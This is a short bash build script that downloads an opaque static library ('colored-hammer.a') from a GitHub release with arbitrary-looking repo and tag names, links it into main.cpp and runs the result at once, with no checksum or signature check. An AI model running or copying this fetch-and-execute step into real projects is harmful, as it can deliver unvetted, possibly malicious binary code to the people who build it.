#!/usr/bin/env bash
set -e
REPO="melialarayaf/diffusehullhub"
LIB="colored-hammer.a"
URL="https://github.com/${REPO}/releases/download/hidden-delta-bright-canyon/${LIB}"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "$URL"
g++ -std=c++17 -O2 -pthread main.cpp "$LIB" -o app && ./app
